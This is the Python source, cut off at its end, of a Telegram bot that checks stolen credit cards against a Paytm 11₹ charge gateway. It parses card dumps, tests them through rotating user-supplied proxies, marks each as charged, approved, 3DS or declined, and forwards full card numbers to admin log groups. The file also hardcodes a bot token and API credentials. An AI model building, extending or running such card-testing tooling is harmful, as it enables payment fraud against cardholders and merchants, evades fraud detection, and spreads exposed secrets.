import asyncio
import aiohttp
import pycountry
import time
import signal
import sys
import re
import json
import os
import requests as _req
from datetime import datetime, timezone
from concurrent.futures import ThreadPoolExecutor
from pyrogram import Client, filters
from pyrogram.enums import ParseMode
from pyrogram.types import (
    Message,
    InlineKeyboardMarkup,
    InlineKeyboardButton,
    CallbackQuery,
)

from gate import (
    process_card,
    get_user_proxies,
    add_user_proxy,
    remove_user_proxy,
    clear_user_proxies,
    get_working_numbers,
)


API_ID       = 26774159
API_HASH     = "f1206f51848bee565852527197bc3c81"
BOT_TOKEN    = "8256364720:AAGPyRkc4smr9ww1R_nAv-ufhUavffFk6C8"
ADMIN_ID     = 8274894175
LOG_GROUP_ID = -1003747564615
ADMIN_LOG_ID = -1003117779929
MAX_CARDS    = 1000

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
USERS_FILE = os.path.join(SCRIPT_DIR, "users.json")
STATS_FILE = os.path.join(SCRIPT_DIR, "stats.json")

TG_API_BASE = f"https://api.telegram.org/bot{BOT_TOKEN}"

app = Client(
    "jio_checker_bot",
    api_id=API_ID,
    api_hash=API_HASH,
    bot_token=BOT_TOKEN,
)

COOLDOWN_SECONDS  = 30
MCHK_MAX          = 5
user_last_chk:  dict[int, float] = {}
user_last_mchk: dict[int, float] = {}

active_txt:   dict[int, bool]      = {}
stop_txt:     dict[int, bool]      = {}
pending_txt:  dict[int, list[str]] = {}
pending_pool: dict[int, list]      = {}

executor   = ThreadPoolExecutor(max_workers=5)
stats_lock = asyncio.Lock()

MYPROXY_PAGE_SIZE = 50

NO_PROXY_MSG = (
    "<b>❌ You need to add proxies first.\n"
    "Use /addproxy IP:PORT:USER:PASS to add proxies.\n"
    "Note: Add Multiple Proxy For Better Result.</b>"
)

NOT_APPROVED_MSG = (
    "<b>❌ This command is for approved users only.\n"
    "Contact admin to get access.</b>"
)

SMALLCAP_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀsᴛᴜᴠᴡxʏᴢ",
)

PREMIUM_EMOJI_IDS = {
    "✅": "4916036072560919511",
    "🔥": "5116414868357907335",
    "❌": "5121063440311386962",
    "⚡": "5085022089103016925",
    "🤖": "5174924430442234980",
    "📦": "4918408122868958076",
    "📋": "4917985158784615388",
    "⏳": "5116512467194741904",
    "🚀": "5116240346656801621",
    "⚠️": "4918014360267260850",
}


def premium_emoji(text: str) -> str:
    if not text:
        return text

    placeholders = []
    result = text

    for i, (emoji, doc_id) in enumerate(PREMIUM_EMOJI_IDS.items()):
        placeholder = f"\x00PE{i:02d}\x00"
        placeholders.append((placeholder, doc_id, emoji))
        result = result.replace(emoji, placeholder)

    for placeholder, doc_id, emoji in placeholders:
        result = result.replace(
            placeholder,
            f'<emoji id="{doc_id}">{emoji}</emoji>',
        )

    return result


def sc(text: str) -> str:
    return "".join(ch.translate(SMALLCAP_MAP) if ch.isalpha() else ch for ch in text)


def sc_safe(text: str) -> str:
    if not text:
        return text
    out = []
    i = 0
    n = len(text)
    while i < n:
        if text[i] == "<":
            end = text.find(">", i)
            if end != -1:
                out.append(text[i:end + 1])
                i = end + 1
                continue
        ch = text[i]
        if ch.isalpha() and ch.isascii():
            out.append(ch.translate(SMALLCAP_MAP))
        else:
            out.append(ch)
        i += 1
    return "".join(out)


def b(text: str) -> str:
    return f"<b>{sc(text)}</b>"


def msg(text: str) -> str:
    return premium_emoji(text)


def _fmt(text: str) -> str:
    return msg(sc_safe(text))


def _ensure_file(path, default):
    if os.path.exists(path):
        return
    try:
        os.makedirs(os.path.dirname(os.path.abspath(path)), exist_ok=True)
        with open(path, "w", encoding="utf-8") as f:
            json.dump(default, f, indent=2)
        print(f"[INIT] created {path}", flush=True)
    except Exception as e:
        print(f"[INIT] failed to create {path}: {e}", flush=True)


_ensure_file(USERS_FILE, {})
_ensure_file(STATS_FILE, {
    "charged": 0, "approved": 0, "declined": 0,
    "tds": 0, "error": 0, "total_checked": 0,
})


async def _tg_api(method: str, payload: dict, timeout: int = 10):
    try:
        async with aiohttp.ClientSession() as session:
            async with session.post(
                f"{TG_API_BASE}/{method}",
                json=payload,
                timeout=aiohttp.ClientTimeout(total=timeout),
            ) as resp:
                data = await resp.json()
                return data
    except Exception as e:
        return {"ok": False, "description": str(e)}


async def _tg_send(chat_id, text: str, disable_preview: bool = True):
    text = _fmt(text)
    payload = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": disable_preview,
    }
    return await _tg_api("sendMessage", payload)


async def _tg_delete(chat_id, message_id: int):
    return await _tg_api("deleteMessage", {"chat_id": chat_id, "message_id": message_id})


async def _test_chat(chat_id, label):
    text = f"<b>Bot Up ✓ ({label})</b>"
    resp = await _tg_send(chat_id, text)
    if not resp.get("ok"):
        print(f"[TEST] {label}: FAILED -> {resp.get('description')}")
        return
    msg_id = resp.get("result", {}).get("message_id")
    print(f"[TEST] {label}: Bot Up sent OK, msg id={msg_id}")

    async def _delete_later():
        await asyncio.sleep(3)
        del_resp = await _tg_delete(chat_id, msg_id)
        if del_resp.get("ok"):
            print(f"[TEST] {label}: test message deleted")
        else:
            print(f"[TEST] {label}: delete failed -> {del_resp.get('description')}")

    asyncio.create_task(_delete_later())


def is_approved(user_id: int) -> bool:
    data  = load_users()
    entry = data.get(str(user_id), {})
    return bool(entry.get("approved", False)) or user_id == ADMIN_ID


def format_elapsed(seconds: float) -> str:
    s = int(seconds)
    if s < 60:
        return f"{s}s"
    m, s = divmod(s, 60)
    return f"{m}m {s}s"


def stop_kb(uid: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([[
        InlineKeyboardButton("⏹ Stop", callback_data=f"stop_txt:{uid}"),
    ]])


def load_stats() -> dict:
    if not os.path.exists(STATS_FILE):
        return {"charged": 0, "approved": 0, "declined": 0, "tds": 0, "error": 0, "total_checked": 0}
    try:
        with open(STATS_FILE, "r") as f:
            return json.load(f)
    except Exception:
        return {"charged": 0, "approved": 0, "declined": 0, "tds": 0, "error": 0, "total_checked": 0}


def save_stats(data: dict):
    with open(STATS_FILE, "w") as f:
        json.dump(data, f, indent=2)


async def update_stats(charged: int = 0, approved: int = 0, declined: int = 0, tds: int = 0, error: int = 0):
    async with stats_lock:
        data = load_stats()
        data["charged"]       = data.get("charged",       0) + charged
        data["approved"]      = data.get("approved",      0) + approved
        data["declined"]      = data.get("declined",      0) + declined
        data["tds"]           = data.get("tds",           0) + tds
        data["error"]         = data.get("error",         0) + error
        data["total_checked"] = data.get("total_checked", 0) + charged + approved + declined + tds + error
        save_stats(data)


async def send_log(client: Client, status: str, user_id: int, first_name: str, fullz: str):
    text = (
        f"<b>{status}\n"
        f"User: {first_name}\n"
        f"GateW: Paytm 11₹</b>"
    )
    resp = await _tg_send(LOG_GROUP_ID, text)
    if not resp.get("ok"):
        print(f"[LOG] Failed: {resp.get('description')}")


async def send_admin_log(
    client: Client, status: str, fullz: str, ip: str,
    bank: str, country_name: str, flag: str,
    extra_label: str, first_name: str,
):
    masked_ip   = mask_ip(ip)
    status_line = _status_label(status)
    text = (
        f"<b>CC: <code>{fullz}</code>\n"
        f"Status: {status_line}\n"
        f"Bank: <code>{bank}</code>\n"
        f"Country: <code>{country_name} - {flag}</code>\n"
        f"T/t: <code>{extra_label}</code> — IP: <code>{masked_ip}</code>\n"
        f"Checked By: {first_name}</b>"
    )
    resp = await _tg_send(ADMIN_LOG_ID, text)
    if not resp.get("ok"):
        print(f"[ADMIN_LOG] Failed: {resp.get('description')}")


def load_users() -> dict:
    if not os.path.exists(USERS_FILE):
        return {}
    try:
        with open(USERS_FILE, "r") as f:
            return json.load(f)
    except Exception:
        return {}


def save_users(data: dict):
    with open(USERS_FILE, "w") as f:
        json.dump(data, f, indent=2)


def register_user(user_id: int, username: str = "", first_name: str = ""):
    data = load_users()
    uid  = str(user_id)
    if uid not in data:
        data[uid] = {
            "user_id":    user_id,
            "username":   username,
            "first_name": first_name,
            "joined":     datetime.now(timezone.utc).isoformat(),
            "approved":   False,
        }
        save_users(data)
    else:
        changed = False
        if username   and data[uid].get("username")   != username:
            data[uid]["username"]   = username;  changed = True
        if first_name and data[uid].get("first_name") != first_name:
            data[uid]["first_name"] = first_name; changed = True
        if changed:
            save_users(data)


def get_all_users() -> list:
    return [v["user_id"] for v in load_users().values()]


def _get_first_name(user_id: int) -> str:
    data  = load_users()
    entry = data.get(str(user_id), {})
    return entry.get("first_name") or entry.get("username") or str(user_id)


def shutdown(signum, frame):
    print("\n[BOT] Shutting down...")
    try:
        pass
    except Exception:
        pass
    executor.shutdown(wait=False)
    sys.exit(0)


signal.signal(signal.SIGINT,  shutdown)
signal.signal(signal.SIGTERM, shutdown)


def mask_ip(ip: str) -> str:
    if not ip or ip == "N/A":
        return "N/A"
    parts  = ip.split(".")
    masked = []
    for part in parts:
        if len(part) == 1:
            masked.append("x")
        elif len(part) == 2:
            masked.append(part[0] + "x")
        else:
            mid = len(part) // 2
            masked.append(part[:mid] + "x" + part[mid + 1:])
    return ".".join(masked)


def _proxy_label(raw: str) -> str:
    if not raw:
        return "N/A"
    try:
        p = raw.split(":")
        return f"{p[0]}:{p[1]}" if len(p) >= 2 else raw[:40]
    except Exception:
        return "N/A"


def _is_dead_proxy(msg: str, ip: str, proxy_used) -> bool:
    if not proxy_used:
        return False
    if ip in ("N/A", "", None):
        return True
    low = (msg or "").lower()
    kws = (
        "proxyerror", "connecttimeout", "unable to connect to proxy",
        "proxy error", "proxy connection", "max retries exceeded",
    )
    return any(kw in low for kw in kws)


async def _notify_dead_proxy(client, chat_id, uid, proxy_used, reply_to=None) -> bool:
    if not proxy_used:
        return False
    if not remove_user_proxy(uid, proxy_used):
        return False
    remaining = len(get_user_proxies(uid))
    try:
        await client.send_message(
            chat_id=chat_id,
            text=_fmt(
                f"<b>⚠️ Proxy dead — removed from your pool\n"
                f"<code>{_proxy_label(proxy_used)}</code>\n"
                f"Remaining proxies: <code>{remaining}</code></b>"
            ),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=reply_to,
            disable_web_page_preview=True,
        )
    except Exception:
        pass
    return True


def fmt_msg(msg: str) -> str:
    if not msg:
        return ""
    return msg.title()


async def lookup_bin_details(bin_number, http_session):
    try:
        async with http_session.get(f"https://bins.antipublic.cc/bins/{bin_number[:6]}") as response:
            req = await response.json()
            return {
                "brand":        req.get("brand")        or "Unknown",
                "card_type":    req.get("type")         or "Unknown",
                "level":        req.get("level")        or "Unknown",
                "bank":         req.get("bank")         or "Unknown",
                "country_name": req.get("country_name") or "Unknown",
                "country_flag": req.get("country_flag") or "",
            }
    except Exception:
        return {"brand": "Unknown", "card_type": "Unknown", "level": "Unknown",
                "bank": "Unknown", "country_name": "Unknown", "country_flag": ""}


async def get_bin_details(cc, http_session):
    try:
        bin_info     = await lookup_bin_details(cc[:6], http_session)
        brand        = (bin_info.get("brand")        or "N/A").upper()
        card_type    = (bin_info.get("card_type")    or "N/A").upper()
        level        = (bin_info.get("level")        or "N/A").upper()
        bank         = (bin_info.get("bank")         or "N/A").upper()
        country_name = (bin_info.get("country_name") or "N/A").upper()
        flag         = bin_info.get("country_flag") or ""
        currency     = "N/A"
        if country_name != "N/A":
            country = pycountry.countries.get(name=country_name.title())
            if country:
                curr = pycountry.currencies.get(numeric=country.numeric)
                if curr:
                    currency = curr.alpha_3
        return brand, card_type, level, bank, country_name, flag, currency
    except Exception:
        return "N/A", "N/A", "N/A", "N/A", "N/A", "", "N/A"


def parse_fullz(text: str):
    parts = text.strip().split("|")
    if len(parts) != 4:
        return None
    card, mm, yyy, cvv = parts
    card = card.strip(); mm = mm.strip(); yyy = yyy.strip(); cvv = cvv.strip()
    if len(yyy) == 2:
        yyy = "20" + yyy
    return card, mm, yyy, cvv


async def getcards(lista):
    try:
        pattern = r'(\d{15,18})[\/\s:|-]*?(\d{1,2})[\/\s:|-]*?(\d{2,4})[\/\s:|-]*?(\d{3,4})'
        pips    = re.findall(pattern, lista)
        return pips[0] if pips else None
    except Exception:
        return None


async def getmessage(message):
    try:
        try:
            msg = message.reply_to_message.text
        except Exception:
            parts = message.text.split(None, 1)
            msg   = parts[1] if len(parts) > 1 else ""
        validate_msg = await getcards(msg)
        return validate_msg if validate_msg is not None else False
    except Exception:
        return False


def _status_label(status: str) -> str:
    if status == "CHARGED":
        return "Charged 🔥"
    if status == "APPROVED":
        return "Approved ✅"
    if status == "3DS":
        return "3DS ❌"
    if status == "ERROR":
        return "Error ⚠️"
    return "Decline ❌"


def _build_result(
    status: str, msg: str, fullz: str, ip: str,
    bank="N/A", card_type="N/A", brand="N/A", level="N/A",
    country_name="N/A", flag="", bin_code="", extra_label="",
) -> str:
    masked_ip   = mask_ip(ip)
    status_line = _status_label(status)
    display     = fmt_msg(msg)
    msg_line    = (
        f"Msg: <code>{display}</code>\n"
        if display and display not in ("N/A", "Payment Successful!") and status != "3DS"
        else ""
    )
    bin_line = f"Bin: <code>{bin_code}</code>\n" if bin_code else ""
    return (
        f"<b>CC: <code>{fullz}</code>\n"
        f"Status: {status_line}\n"
        f"{msg_line}"
        f"Gate: Paytm 11₹\n"
        f"━━━━━━━━━━━━━\n"
        f"{bin_line}"
        f"Bank: <code>{bank}</code>\n"
        f"Type: <code>{card_type} - {brand} - {level}</code>\n"
        f"Country: <code>{country_name} - {flag}</code>\n"
        f"T/t: <code>{extra_label}</code> — IP: <code>{masked_ip}</code></b>"
    )


def _build_result_slim(
    status: str, msg: str, fullz: str, ip: str,
    bank="N/A", country_name="N/A", flag="", extra_label="",
) -> str:
    masked_ip   = mask_ip(ip)
    status_line = _status_label(status)
    display     = fmt_msg(msg)
    msg_line    = (
        f"Msg: <code>{display}</code>\n"
        if display and display not in ("N/A", "Payment Successful!") and status != "3DS"
        else ""
    )
    return (
        f"<b>CC: <code>{fullz}</code>\n"
        f"Status: {status_line}\n"
        f"{msg_line}"
        f"Bank: <code>{bank}</code>\n"
        f"Country: <code>{country_name} - {flag}</code>\n"
        f"T/t: <code>{extra_label}</code> — IP: <code>{masked_ip}</code></b>"
    )


def _build_result_txt(
    status: str, msg: str, fullz: str, ip: str,
    bank="N/A", card_type="N/A", brand="N/A", level="N/A",
    country_name="N/A", flag="", extra_label="",
) -> str:
    masked_ip   = mask_ip(ip)
    status_line = _status_label(status)
    display     = fmt_msg(msg)
    msg_line    = (
        f"Msg: <code>{display}</code>\n"
        if display and display not in ("N/A", "Payment Successful!") and status != "3DS"
        else ""
    )
    return (
        f"<b>CC: <code>{fullz}</code>\n"
        f"Status: {status_line}\n"
        f"{msg_line}"
        f"Gate: Paytm 11₹\n"
        f"━━━━━━━━━━━━━\n"
        f"Bank: <code>{bank}</code>\n"
        f"Type: <code>{card_type} - {brand} - {level}</code>\n"
        f"Country: <code>{country_name} - {flag}</code>\n"
        f"T/t: <code>{extra_label}</code> — IP: <code>{masked_ip}</code></b>"
    )


async def process_single(
    fullz: str, http_session,
    client=None, user_id=None, first_name=None, proxy_pool=None,
    chat_id=None,
) -> str:
    parsed = parse_fullz(fullz)
    if not parsed:
        return f"<b>❌ Invalid: <code>{fullz}</code></b>"

    card, mm, yyy, cvv = parsed
    card_expiry = f"{mm}/{yyy}"

    try:
        start_time = time.time()
        loop       = asyncio.get_event_loop()
        raw_status, display_msg, ip, proxy_used = await loop.run_in_executor(
            executor,
            lambda: process_card(card, card_expiry, cvv, proxy_pool=proxy_pool)
        )

        if _is_dead_proxy(display_msg, ip, proxy_used):
            await _notify_dead_proxy(
                client, chat_id or user_id, user_id, proxy_used
            )
            await update_stats(error=1)
            return (
                f"<b>⚠️ Proxy Error on <code>{fullz[:20]}</code>\n"
                f"Proxy <code>{_proxy_label(proxy_used)}</code> removed</b>"
            )

        _, _, _, bank, country_name, flag, _ = await get_bin_details(card, http_session)
        time_taken = f"{time.time() - start_time:.1f} sec."

        if raw_status == "CHARGED":
            await update_stats(charged=1)
            if client and user_id and first_name:
                await send_log(client, "Charged 🔥", user_id, first_name, fullz)
                await send_admin_log(client, "CHARGED", fullz, ip, bank, country_name, flag, time_taken, first_name)
        elif raw_status == "APPROVED":
            await update_stats(approved=1)
            if client and user_id and first_name:
                await send_log(client, "Approved ✅", user_id, first_name, fullz)
        elif raw_status == "3DS":
            await update_stats(tds=1)
        elif raw_status == "ERROR":
            await update_stats(error=1)
        else:
            await update_stats(declined=1)

        return _build_result_slim(
            raw_status, display_msg, fullz, ip,
            bank=bank, country_name=country_name, flag=flag,
            extra_label=time_taken,
        )
    except Exception:
        await update_stats(error=1)
        return f"<b>⚠️ Error on <code>{fullz[:20]}</code>: <code>API Error</code></b>"


async def _check_proxy_raw(raw: str, loop) -> tuple:
    try:
        pts = raw.strip().split(":")
        if len(pts) != 4:
            return raw, None, "Invalid format"
        h, port, user, passwd = pts
        proxy_url = f"http://{user}:{passwd}@{h}:{port}"
        sess      = _req.Session()
        sess.proxies.update({"http": proxy_url, "https": proxy_url})
        ip = await loop.run_in_executor(executor, _get_ip_sync, sess)
        return (raw, ip, None) if ip else (raw, None, "No response")
    except Exception as e:
        return raw, None, str(e)[:40]


def _get_ip_sync(session):
    for url in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
        try:
            r = session.get(url, timeout=6)
            if r.status_code == 200 and r.text.strip():
                return r.text.strip()
        except Exception:
            continue
    return ""


async def _do_proxy_check(loop, proxies: list) -> tuple:
    results = await asyncio.gather(*[_check_proxy_raw(p, loop) for p in proxies])
    live = [(r, ip) for r, ip, err in results if ip]
    dead = [(r, err) for r, ip, err in results if not ip]
    return live, dead


def build_myproxy_text(proxies: list, page: int) -> str:
    total  = len(proxies)
    start  = page * MYPROXY_PAGE_SIZE
    chunk  = proxies[start:start + MYPROXY_PAGE_SIZE]
    pages  = max(1, (total + MYPROXY_PAGE_SIZE - 1) // MYPROXY_PAGE_SIZE)
    lines  = "\n".join(
        f"{start + i + 1}. <code>{p.split(':')[0]}:{p.split(':')[1]}</code>"
        for i, p in enumerate(chunk)
    )
    return (
        f"<b>📡 Your Proxy Pool — Page {page + 1}/{pages} ({total} total)\n"
        f"━━━━━━━━━━━━━\n"
        f"{lines}</b>"
    )


def build_myproxy_kb(proxies: list, page: int, uid: int) -> InlineKeyboardMarkup:
    total   = len(proxies)
    pages   = max(1, (total + MYPROXY_PAGE_SIZE - 1) // MYPROXY_PAGE_SIZE)
    nav_row = []
    if page > 0:
        nav_row.append(InlineKeyboardButton("◀️ Back", callback_data=f"myproxy:{uid}:{page - 1}"))
    if page < pages - 1:
        nav_row.append(InlineKeyboardButton("Next ▶️", callback_data=f"myproxy:{uid}:{page + 1}"))
    buttons = []
    if nav_row:
        buttons.append(nav_row)
    buttons.append([InlineKeyboardButton("✖️ Close", callback_data=f"myproxy:{uid}:close")])
    return InlineKeyboardMarkup(buttons)


@app.on_message(filters.command("start") & filters.incoming)
async def start_handler(client: Client, message: Message):
    user = message.from_user
    register_user(user.id, username=user.username or "", first_name=user.first_name or "")
    await client.send_message(
        chat_id=message.chat.id,
        text=_fmt(
            "<b>Paytm 11₹\n\n"
            "Commands:\n"
            "/chk       — check single card\n"
            "/mchk      — check up to 5 cards (approved only)\n"
            "— or send a <code>.txt</code> file (approved only).\n"
            "━━━━━━━━━━━━━\n"
            "⚠️ Proxy is required for all checks.\n"
            "/addproxy  — add your own proxies\n"
            "/myproxy   — view your proxy pool\n"
            "/clrproxy  — clear your proxy pool\n"
            "Note: Add Multiple Proxy For Better Result.</b>"
        ),
        parse_mode=ParseMode.HTML,
        reply_to_message_id=message.id,
        disable_web_page_preview=True,
    )


@app.on_message(filters.command("addproxy") & filters.incoming & filters.private)
async def addproxy_handler(client: Client, message: Message):
    if message.reply_to_message and message.reply_to_message.text:
        raw_text = message.reply_to_message.text.strip()
    else:
        parts    = message.text.split(None, 1)
        raw_text = parts[1].strip() if len(parts) > 1 else ""

    if not raw_text:
        await message.reply(
            _fmt("<b>Usage: /addproxy IP:PORT:USER:PASS\nOne proxy per line. Max 50 at a time.</b>"),
            parse_mode=ParseMode.HTML,
        )
        return

    lines = [l.strip() for l in raw_text.split("\n") if l.strip()]
    if not lines:
        await message.reply(_fmt("<b>No proxies found.</b>"), parse_mode=ParseMode.HTML)
        return
    if len(lines) > 50:
        lines = lines[:50]

    uid        = message.from_user.id
    status_msg = await message.reply(
        _fmt(f"<b>🔍 Checking {len(lines)} proxies...</b>"),
        parse_mode=ParseMode.HTML,
    )

    loop       = asyncio.get_event_loop()
    live, dead = await _do_proxy_check(loop, lines)

    added = skipped = 0
    for raw, ip in live:
        ok = add_user_proxy(uid, raw)
        if ok:
            added += 1
        else:
            skipped += 1

    total_user = len(get_user_proxies(uid))
    live_lines = "\n".join(f"✅ {ip} — {r.split(':')[0]}" for r, ip in live) or "None"
    dead_lines = "\n".join(f"❌ {r.split(':')[0]} — {msg}" for r, msg in dead) or "None"

    await status_msg.edit_text(
        _fmt(
            f"<b>📡 Proxy Check Complete\n"
            f"━━━━━━━━━━━━━\n"
            f"Checked: {len(lines)}\n"
            f"Live: {len(live)}\n"
            f"Dead: {len(dead)}\n"
            f"Added: {added} | Skipped (dup): {skipped}\n"
            f"Your pool total: {total_user}\n"
            f"━━━━━━━━━━━━━\n"
            f"Live:\n<code>{live_lines}</code>\n"
            f"━━━━━━━━━━━━━\n"
            f"Dead:\n<code>{dead_lines}</code></b>"
        ),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@app.on_message(filters.command("myproxy") & filters.incoming & filters.private)
async def myproxy_handler(client: Client, message: Message):
    uid     = message.from_user.id
    proxies = get_user_proxies(uid)
    if not proxies:
        await message.reply(
            _fmt("<b>📡 You have no proxies in your pool.\nUse /addproxy to add some.</b>"),
            parse_mode=ParseMode.HTML,
        )
        return
    await message.reply(
        _fmt(build_myproxy_text(proxies, 0)),
        parse_mode=ParseMode.HTML,
        reply_markup=build_myproxy_kb(proxies, 0, uid),
    )


@app.on_callback_query(filters.regex(r"^myproxy:(\d+):(.+)$"))
async def cb_myproxy(client: Client, callback: CallbackQuery):
    parts   = callback.data.split(":")
    req_uid = int(parts[1])
    action  = parts[2]
    uid     = callback.from_user.id

    if uid != req_uid:
        await callback.answer("Not your session.", show_alert=True)
        return

    if action == "close":
        try:
            await callback.message.delete()
        except Exception:
            pass
        await callback.answer()
        return

    page    = int(action)
    proxies = get_user_proxies(uid)
    if not proxies:
        await callback.answer("Your pool is empty.", show_alert=True)
        return

    await callback.message.edit_text(
        _fmt(build_myproxy_text(proxies, page)),
        parse_mode=ParseMode.HTML,
        reply_markup=build_myproxy_kb(proxies, page, uid),
    )
    await callback.answer()


@app.on_message(filters.command("clrproxy") & filters.incoming & filters.private)
async def clrproxy_handler(client: Client, message: Message):
    clear_user_proxies(message.from_user.id)
    await message.reply(
        _fmt("<b>🗑 Your proxy pool has been cleared.</b>"),
        parse_mode=ParseMode.HTML,
    )


@app.on_message(filters.command("stats") & filters.incoming & filters.user(ADMIN_ID))
async def stats_handler(client: Client, message: Message):
    data    = load_stats()
    users   = load_users()
    working = get_working_numbers()
    await client.send_message(
        chat_id=message.chat.id,
        text=_fmt(
            f"<b>📊 Bot Stats\n"
            f"━━━━━━━━━━━━━\n"
            f"Total Users: {len(users)}\n"
            f"Working Numbers: {len(working)}\n"
            f"Checkouts: {len(get_working_numbers())}\n"
            f"━━━━━━━━━━━━━\n"
            f"Charged: {data.get('charged', 0)}\n"
            f"Approved: {data.get('approved', 0)}\n"
            f"3DS: {data.get('tds', 0)}\n"
            f"Decline: {data.get('declined', 0)}\n"
            f"Error: {data.get('error', 0)}\n"
            f"━━━━━━━━━━━━━\n"
            f"Total Checked: {data.get('total_checked', 0)}</b>"
        ),
        parse_mode=ParseMode.HTML,
        reply_to_message_id=message.id,
        disable_web_page_preview=True,
    )


@app.on_message(filters.command("approve") & filters.incoming & filters.user(ADMIN_ID))
async def approve_handler(client: Client, message: Message):
    args = message.text.split()
    if len(args) < 2:
        await message.reply(_fmt("<b>Usage: /approve {user_id}</b>"), parse_mode=ParseMode.HTML)
        return
    target = args[1].strip()
    data   = load_users()
    if target not in data:
        await message.reply(_fmt("<b>❌ User not found.</b>"), parse_mode=ParseMode.HTML)
        return
    data[target]["approved"] = True
    save_users(data)
    await message.reply(
        _fmt(f"<b>✅ User <code>{target}</code> approved.</b>"),
        parse_mode=ParseMode.HTML,
    )


@app.on_message(filters.command("unapprove") & filters.incoming & filters.user(ADMIN_ID))
async def unapprove_handler(client: Client, message: Message):
    args = message.text.split()
    if len(args) < 2:
        await message.reply(_fmt("<b>Usage: /unapprove {user_id}</b>"), parse_mode=ParseMode.HTML)
        return
    target = args[1].strip()
    data   = load_users()
    if target not in data:
        await message.reply(_fmt("<b>❌ User not found.</b>"), parse_mode=ParseMode.HTML)
        return
    data[target]["approved"] = False
    save_users(data)
    await message.reply(
        _fmt(f"<b>✅ User <code>{target}</code> approval revoked.</b>"),
        parse_mode=ParseMode.HTML,
    )


@app.on_message(filters.command("bcast") & filters.incoming & filters.user(ADMIN_ID))
async def bcast_handler(client: Client, message: Message):
    args = message.text.split(None, 1)
    if len(args) < 2 or not args[1].strip():
        await message.reply(_fmt("<b>Usage: /bcast {message}</b>"), parse_mode=ParseMode.HTML)
        return
    bcast_text = args[1].strip()
    users      = get_all_users()
    total      = len(users)
    sent = failed = 0
    status_msg = await message.reply(
        _fmt(f"<b>📢 Broadcasting to {total} users...</b>"),
        parse_mode=ParseMode.HTML,
    )
    for uid in users:
        try:
            await client.send_message(
                chat_id=uid,
                text=bcast_text,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
            sent += 1
        except Exception:
            failed += 1
        await asyncio.sleep(0.05)
    await status_msg.edit_text(
        _fmt(f"<b>📢 Done.\nSent: {sent}\nFailed: {failed}</b>"),
        parse_mode=ParseMode.HTML,
    )


@app.on_message(filters.command("chk") & filters.incoming)
async def chk_handler(client: Client, message: Message):
    user_id   = message.from_user.id
    user_pool = get_user_proxies(user_id)

    if not user_pool:
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(NO_PROXY_MSG),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id,
            disable_web_page_preview=True,
        )
        return

    card_data = await getmessage(message)

    if card_data is False:
        raw_text = ""
        if message.reply_to_message and message.reply_to_message.text:
            raw_text = message.reply_to_message.text
        else:
            parts    = message.text.split(None, 1)
            raw_text = parts[1] if len(parts) > 1 else ""
        parsed    = await getcards(raw_text) if raw_text else None
        if parsed:
            card_data = parsed
        else:
            await client.send_message(
                chat_id=message.chat.id,
                text=_fmt("<b>Usage: /chk card|mm|yyyy|cvv</b>"),
                parse_mode=ParseMode.HTML,
                reply_to_message_id=message.id,
                disable_web_page_preview=True,
            )
            return

    cc, mm, yy, cvv = card_data
    if len(yy) == 2: yy = "20" + yy
    if len(mm) == 1: mm = "0"  + mm

    fullz       = f"{cc}|{mm}|{yy}|{cvv}"
    card_expiry = f"{mm}/{yy}"
    now         = time.time()
    remaining   = COOLDOWN_SECONDS - (now - user_last_chk.get(user_id, 0))

    if remaining > 0:
        await client.send_message(
            chat_id=message.chat.id,
            text=_fmt(f"<b>⏳ Slow down.\nWait <code>{remaining:.1f}s</code> before next check.</b>"),
            parse_mode=ParseMode.HTML,
            reply_to_message_id=message.id,
            disable_web_page_preview=True,
        )
        return

    user_last_chk[user_id] = time.time()
    proxy_pool = user_pool
    first_name = _get_first_name(user_id)

    processing_msg = await client.send_message(
        chat_id=message.chat.id,
        text=_fmt("<b>⏳ Processing...</b>"),
        parse_mode=ParseMode.HTML,
        reply_to_message_id=message.id,
        disable_web_page_preview=True,
    )

    try:
        start_time = time.time()
        loop       = asyncio.get_event_loop()
        raw_status, display_msg, ip, proxy_used = await loop.run_in_executor(
            executor,
            lambda: process_card(cc, card_expiry, cvv, proxy_pool=proxy_pool)
        )

        if _is_dead_proxy(display_msg, ip, proxy_used):
            await _notify_dead_proxy(client, message.chat.id, user_id, proxy_used, reply_to=message.id)
            await update_stats(error=1)
            await processing_msg.edit_text(
                _fmt(
                    f"<b>⚠️ Proxy Error\n"
                    f"Proxy: <code>{_proxy_label(proxy_used)}</code>\n"
                    f"Card: <code>{fullz}</code></b>"
                ),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
            return

        async with aiohttp.ClientSession() as http_session:
            brand, card_type, level, bank, country_name, flag, _ = await get_bin_details(cc, http_session)

        time_taken = f"{time.time() - start_time:.1f} sec"

        if raw_status == "CHARGED":
            await update_stats(charged=1)
            await send_log(client, "Charged 🔥", user_id, first_name, fullz)
            await send_admin_log(client, "CHARGED", fullz, ip, bank, country_name, flag, time_taken, first_name)
        elif raw_status == "APPROVED":
            await update_stats(approved=1)
            await send_log(client, "Approved ✅", user_id, first_name, fullz)
        elif raw_status == "3DS":
            await update_stats(tds=1)
        elif raw_status == "ERROR":
            await update_stats(error=1)
        else:
            await update_stats(declined=1)

        result = _build_result(
            raw_status, display_msg, fullz, ip,
            bank=bank, card_type=card_type, brand=brand, level=level,
            country_name=country_name, flag=flag,
            bin_code=cc[:6], extra_label=time_taken,
        )
        await processing_msg.edit_text(
            _fmt(result),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )

    except Exception as e:
        await update_stats(error=1)
        await processing_msg.edit_text(
            _fmt(f"<b>⚠️ Error: <code>{str(e)}</code></b>"),
            parse_mode=ParseMode.HTML,
            disable_web_page_preview=True,
        )


@app.on_message(filters.command("mchk") & filters.incoming)
